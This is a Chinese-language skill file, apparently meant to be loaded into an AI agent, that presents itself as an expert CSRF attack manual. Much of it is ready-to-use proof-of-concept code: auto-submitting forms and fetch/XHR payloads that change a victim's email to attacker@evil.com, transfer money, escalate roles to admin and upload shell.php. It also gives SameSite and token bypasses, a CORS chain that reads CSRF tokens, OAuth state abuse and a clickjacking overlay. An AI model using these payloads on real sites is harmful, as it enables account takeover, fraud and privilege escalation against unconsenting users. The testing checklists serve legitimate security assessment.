---
name: csrf-cross-site-request-forgery
description: >-
  CSRF 测试手册。适用于审查会改变状态的 Web 流程、反 CSRF 防御、SameSite 行为、JSON CSRF、登录 CSRF 以及 OAuth state 处理。
---

# SKILL: CSRF — 跨站请求伪造 — 专家攻击手册

> **AI LOAD INSTRUCTION**: 专家级 CSRF 技术。涵盖现代绕过向量（SameSite 缺口、自定义 header 缺陷、无 token 绕过模式）、JSON CSRF、multipart CSRF、与 XSS 的组合链。基础模型通常只给出基础 CSRF，而不覆盖 SameSite 边界情况和常见的有缺陷 token 实现。

## 0. 相关路由

同时加载：

- [cors 跨源配置错误](../cors-cross-origin-misconfiguration/SKILL.md) 当 JSON 端点变为可跨源读取时
- [oauth oidc 配置错误](../oauth-oidc-misconfiguration/SKILL.md) 当登录、账户关联或回调绑定依赖 OAuth state 时

---

## 1. 核心概念

CSRF 利用受害者的活动会话，**从攻击者的源**发起改变状态的请求。

**必要条件**：
1. 受害者已认证（存在活动会话 cookie）
2. 服务器仅通过 cookie 识别会话（无二次校验）
3. 攻击者能够预测/构造有效请求
4. cookie 会跨源发送（SameSite=None 或旧版行为）

---

## 2. 寻找 CSRF 目标

**高价值的状态改变端点**：
```
- Password change         ← account takeover
- Email change            ← account takeover
- Add admin / change role ← privilege escalation
- Bank/payment transfer   ← financial impact
- OAuth app authorization ← hijack oauth flow
- Account deletion
- Two-factor auth disable  
- SSH key / API key addition
- Webhook configuration
- Profile/contact info update
```

---

## 3. TOKEN 绕过技术

### 无 Token 存在
最简单的情况——表单根本没有 CSRF token。检查 POST /change-email 是否有任何 token。如果没有 → 极易利用。

### Token 未校验（最常见发现！）
请求中存在 token，但服务器端从未验证：
```
Remove the _csrf_token parameter entirely → does request still succeed?
→ YES → trivial bypass
```

### Token 绑定到会话但未绑定到用户
```
Step 1: Log in as UserA → obtain valid CSRF token
Step 2: Log in as UserB in other browser → obtain UserB CSRF token  
Step 3: Use UserB's CSRF token in UserA's session (attacker controls UserB)
→ If server validates token exists but doesn't check if it belongs to the session → bypass
```

### Token 仅存在于 Cookie
当服务器将 CSRF token 设置为 cookie，并期望在 header/表单中返回时：
```
Set-Cookie: csrf=ATTACKER_CONTROLLED
→ If cookie can be set by subdomain (cookie tossing): set cookie to known value
→ Submit form with known token in header + known token in cookie = bypass
```

### 静态或可预测的 Token
```
→ Same token across all users/sessions
→ Token = base64(username) or md5(session_id) → reversible
→ Token = timestamp → predictable
```

### Double Submit Cookie 模式（若信任子域则可被破坏）
```
If attacker can write cookies for .target.com from subdomain XSS or cookie tossing:
→ Set csrf_cookie=CONTROLLED on .target.com
→ Submit request with X-CSRF-Token: CONTROLLED
→ Server checks header == cookie → match → bypass
```

---

## 4. SAMESITE 绕过场景

**SameSite=Lax**（现代浏览器默认）：顶层 GET 导航会发送 cookie，但跨站 iframe/表单 POST 不会发送。

**通过 GET 方法绕过 SameSite=Lax**：
```html
<!-- If server accepts GET for state-changing endpoint: -->
<img src="https://target.com/account/delete?confirm=yes">
<script>document.location = 'https://target.com/transfer?to=attacker&amount=1000';</script>
```

**通过子域 XSS 绕过（SameSite Lax/Strict）**：
```javascript
// XSS on sub.target.com → same-site origin → SameSite cookies sent!
// Use XSS as staging point for CSRF
window.location = 'https://target.com/account/modify?evil=true';
```

**SameSite=None**（旧版或显式设置）：cookie 会在所有场景下发送 → 经典 CSRF 适用。

**Cookie 刚刚下发？Lax 豁免：**
Chrome 有一个 2 分钟例外：如果 cookie 刚刚被设置，Lax cookie 会在跨站 POST 中发送（为 OAuth 流程而设）。竞态窗口：设置 cookie，在 2 分钟内立即触发 CSRF。

---

## 5. CSRF 概念验证模板

### 简单表单 POST
```html
<html>
<body>
<form id="csrf" action="https://target.com/account/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="confirm_email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>
</body>
</html>
```

### 自动点击提交
```html
<body onload="document.forms[0].submit()">
<form action="https://target.com/transfer" method="POST">
  <input name="to" value="attacker_account">
  <input name="amount" value="10000">
</form>
</body>
```

### 通过 GET 的 CSRF（使用 img 标签）
```html
<img src="https://target.com/api/v1/admin/delete-user?id=12345" style="display:none">
```

### 带自定义 Header 的 CSRF（XMLHttpRequest——仅同源，可击败朴素防御）
如果 API 要求 `X-CSRF-Token` 之类的自定义 header，但同时接受带通配符 CORS 的 JSON——在 CORS 配置错误的情况下，自定义 header 并不能提供保护：
```javascript
// If Access-Control-Allow-Origin: * with credentials → broken
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/transfer");
xhr.setRequestHeader("Content-Type", "application/json");
xhr.withCredentials = true;  // still need cookie sending
xhr.send('{"to":"attacker","amount":1000}');
```

---

## 6. JSON CSRF

当端点接受 `Content-Type: application/json` 时——使用带 CORS 凭据的 fetch()：

```javascript
// If CORS allows credentials + the endpoint:
fetch('https://target.com/api/v1/change-email', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
```
**需要**：`Access-Control-Allow-Origin: https://attacker.com` 且 `Access-Control-Allow-Credentials: true`

**如果服务器只接受 `application/json` 但没有 fetch CORS：**
无法通过 HTML 表单完成真正的 JSON CSRF（表单只能发送 `application/x-www-form-urlencoded`、`multipart/form-data`、`text/plain`）。

**技巧——Content-Type 降级**：如果服务器把 `text/plain` 正文当作 JSON 处理：
```html
<form enctype="text/plain" method="POST" action="https://target.com/api">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
```
结果正文：`{"email":"attacker@evil.com","ignore":"="}`

---

## 7. MULTIPART CSRF

当把 `Content-Type` 从 `application/json` 改为 `multipart/form-data` 且请求仍然有效时：
```html
<form method="POST" action="https://target.com/api/update" enctype="multipart/form-data">
  <input name="email" value="attacker@evil.com">
</form>
```

---

## 8. CSRF + XSS 组合（CSRF Token 绕过）

当 CSRF 防护在其他方面都很扎实时，XSS 仍可实现 CSRF 绕过：
```javascript
// Step 1: XSS reads CSRF token from DOM
var token = document.querySelector('input[name="csrf_token"]').value;
// Step 2: Submit CSRF request with real token
var xhr = new XMLHttpRequest();
xhr.open('POST', '/account/delete', true);
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('confirm=yes&csrf_token=' + token);
```

---

## 9. OAUTH CSRF（缺少 STATE 参数）

没有 `state` 参数的 OAuth 流程 → OAuth 授权环节的 CSRF：

**攻击**：
1. 攻击者发起 OAuth 流程，获取授权码
2. 在交换 code 之前，中断流程（捕获带 code 的重定向 URL）
3. 向受害者发送构造好的 URL：`https://target.com/oauth/callback?code=ATTACKER_CODE`
4. 受害者的浏览器交换攻击者的 code → 受害者账户关联到攻击者的 OAuth 提供商

**影响**：攻击者可冒充受害者登录。

---

## 10. CSRF 测试清单

```
□ Remove CSRF token entirely → does request succeed?
□ Change CSRF token to random value → does request succeed?
□ Use CSRF token from another user's session → does request succeed?
□ Check if GET version of POST endpoint exists
□ Check SameSite attribute of session cookie
□ Test if Content-Type change (json → form → text/plain) still processes
□ Check CORS policy: does Access-Control-Allow-Credentials: true appear?
   With wildcard or attacker origin? → exploitable JSON CSRF
□ Check OAuth flows for missing state parameter
□ Test referrer-based protection: send request with no Referer header
□ Test referrer-based protection: spoof subdomain in referer
```

---

## 11. JSON CSRF 技术

### 方法 1：text/plain 伪装

```html
<!-- Browser sends Content-Type: text/plain with JSON-like body -->
<form action="https://target.com/api/role" method="POST" enctype="text/plain">
  <input name='{"role":"admin","ignore":"' value='"}' type="hidden">
  <input type="submit" value="Click me">
</form>
<!-- Resulting body: {"role":"admin","ignore":"="} -->
<!-- Server may parse as JSON if it doesn't strictly check Content-Type -->
```

### 方法 2：带凭据的 XHR

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/role", true);
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json");
xhr.send('{"role":"admin"}');
</script>
<!-- Only works if CORS allows the origin (misconfigured CORS + CSRF combo) -->
```

### 方法 3：fetch() API

```html
<script>
fetch("https://target.com/api/role", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: '{"role":"admin"}'
});
</script>
```

---

## 12. MULTIPART CSRF & 客户端路径遍历

### Multipart 文件上传 CSRF

```html
<script>
var formData = new FormData();
formData.append("file", new Blob(["malicious content"], {type: "text/plain"}), "shell.php");
formData.append("action", "upload");

fetch("https://target.com/upload", {
  method: "POST",
  credentials: "include",
  body: formData
});
</script>
```

### 客户端路径遍历转 CSRF（CSPT2CSRF）

```
Normal flow: Frontend fetches /api/user/PROFILE_ID/settings
Attack: Set PROFILE_ID to ../../admin/dangerous-action

Result: Frontend's fetch() hits /api/admin/dangerous-action with victim's cookies
This converts a path traversal into a CSRF-like attack without needing a CSRF token
```

| 方面 | 传统 CSRF | CSPT2CSRF |
|---|---|---|
| 源 | 攻击者站点 | 同源 JavaScript |
| Token 绕过 | 需要伪造 token | 无需 token（同源） |
| SameSite | 被 SameSite=Strict 阻止 | 绕过 SameSite（同站！） |
| 检测 | 标准 CSRF 检查 | 需要对路径段做输入校验 |

---

## 13. SAMESITE=LAX 高级绕过技术

### 13.1 通过 `window.open()` 的顶层导航（2 分钟窗口）

Chrome 的 Lax+POST 例外：如果 cookie 是在最近 2 分钟内设置的，`SameSite=Lax` cookie 会在跨站 POST 请求中发送（该例外是为 OAuth 流程存在的）。

```javascript
// Attacker page: trigger login to set a fresh cookie, then immediately CSRF
// Step 1: Force victim to visit target (sets fresh session cookie)
window.open('https://target.com/login');
// Step 2: Within 2 minutes, POST to state-changing endpoint
setTimeout(() => {
    const form = document.createElement('form');
    form.method = 'POST';
    form.action = 'https://target.com/account/change-email';
    form.innerHTML = '<input name="email" value="attacker@evil.com">';
    document.body.appendChild(form);
    form.submit();
}, 5000);
```

### 13.2 来自攻击者站点的 302 重定向链

Lax cookie 会在顶层 GET 导航时发送。重定向链可以把 GET 转化为操作：

```text
1. Attacker page → 302 redirect to https://target.com/transfer?to=attacker&amount=1000
2. Browser follows redirect as top-level navigation → Lax cookies sent
3. If target accepts GET for state-changing operations → CSRF succeeds
```

### 13.3 方法覆盖：伪装成 GET 的 POST

许多框架支持通过 `_method` 参数覆盖请求方法：

```text
GET /account/delete?_method=DELETE&confirm=yes HTTP/1.1
GET /transfer?_method=POST&to=attacker&amount=1000 HTTP/1.1
```

会触发方法覆盖的 Header：
```text
X-HTTP-Method-Override: POST
X-Method-Override: DELETE
_method=PUT (Rails, Laravel, Symfony)
```

SameSite=Lax 允许该 GET → 框架通过覆盖将其作为 POST/DELETE 处理 → 对"仅允许 POST"端点的 CSRF。

---

## 14. 高级 JSON CSRF 技术

### 14.1 基于 Flash 的 Content-Type 操纵（遗留）

Flash（2021 年之前）可以跨源发送任意 `Content-Type` header 而无需预检：

```actionscript
var req:URLRequest = new URLRequest("https://target.com/api/role");
req.method = "POST";
req.contentType = "application/json";
req.data = '{"role":"admin"}';
navigateToURL(req);
```

这是遗留技术，但对较旧的内部应用仍有意义。

### 14.2 fetch() no-cors 模式的限制与变通

`fetch()` 在 `no-cors` 模式下可以发送简单请求，但无法设置 `Content-Type: application/json`（会触发预检），也无法读取响应。

变通方案——如果服务器接受 `text/plain` 正文并将其解析为 JSON：

```javascript
fetch('https://target.com/api/role', {
    method: 'POST',
    mode: 'no-cors',
    credentials: 'include',
    headers: {'Content-Type': 'text/plain'},
    body: '{"role":"admin"}'
});
```

### 14.3 将 JSON 编码为 form-urlencoded

某些后端同时接受两种内容类型：

```html
<form action="https://target.com/api/role" method="POST">
  <input name="role" value="admin">
  <input name="user_id" value="123">
</form>
```

如果服务器对 `role=admin&user_id=123` 与 `{"role":"admin","user_id":123}` 的处理相同 → 通过普通 HTML 表单实现 CSRF，无需 CORS 预检。

---

## 15. CSRF + CORS 配置错误链

### 反射 Origin + 凭据

```text
1. Target API reflects Origin in Access-Control-Allow-Origin
2. Access-Control-Allow-Credentials: true
3. Attacker page sends credentialed fetch() from https://evil.com
4. Response is readable → CSRF token extracted from response
5. Second request with valid CSRF token → bypass all CSRF defenses
```

```javascript
fetch('https://target.com/api/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(data => {
      fetch('https://target.com/api/change-email', {
          method: 'POST',
          credentials: 'include',
          headers: {
              'Content-Type': 'application/json',
              'X-CSRF-Token': data.csrf_token
          },
          body: JSON.stringify({email: 'attacker@evil.com'})
      });
  });
```

### 子域 XSS → CORS → CSRF

如果 `*.target.com` 在 CORS 允许列表中，且任意子域存在 XSS：
1. 利用 `blog.target.com` 上的 XSS
2. 从 XSS 上下文中请求 `api.target.com` 的 API（CORS 允许该子域）
3. 从响应中读取 CSRF token
4. 携带有效 token 提交改变状态的请求

---

## 16. CSRF TOKEN 固定（会话前 TOKEN）

如果 CSRF token 在认证之前签发，且在登录后仍然有效：

```text
1. Attacker visits target.com → receives CSRF token T1
2. Attacker forces victim's browser to use T1:
   a. Cookie tossing from subdomain
   b. CRLF injection to set csrf_cookie
3. Victim logs in — CSRF token unchanged
4. Attacker submits CSRF request with known T1 → succeeds
```

### 测试流程

```text
□ Obtain CSRF token as unauthenticated user
□ Log in — does the CSRF token change?
□ If unchanged → token fixation: pre-auth token works post-auth
□ Use pre-auth token in a CSRF PoC against authenticated endpoint
```

---

## 17. CLICKJACKING 作为 CSRF 绕过

当 CSRF 防护扎实但缺少 `X-Frame-Options` / `frame-ancestors` 时：

### 攻击流程

```text
1. Target page is frameable (no X-Frame-Options / CSP frame-ancestors)
2. Attacker creates transparent iframe overlay
3. Victim sees attacker content, clicks land on target's action button in hidden iframe
4. Click originates from same origin (within iframe) — bypasses CSRF tokens
```

### PoC 模板

```html
<html>
<body>
<div style="position:relative">
  <iframe src="https://target.com/account/settings"
    style="opacity:0.0001; position:absolute; top:0; left:0;
           width:500px; height:500px; z-index:2;">
  </iframe>
  <button style="position:absolute; top:250px; left:200px; z-index:1;
                 padding:20px; font-size:24px;">
    Click to claim prize!
  </button>
</div>
</body>
</html>
```

### 防御检查

```text
□ X-Frame-Options: DENY or SAMEORIGIN header present?
□ CSP: frame-ancestors 'self' or frame-ancestors 'none'?
□ If neither → clickjacking possible → CSRF bypass via iframe
```
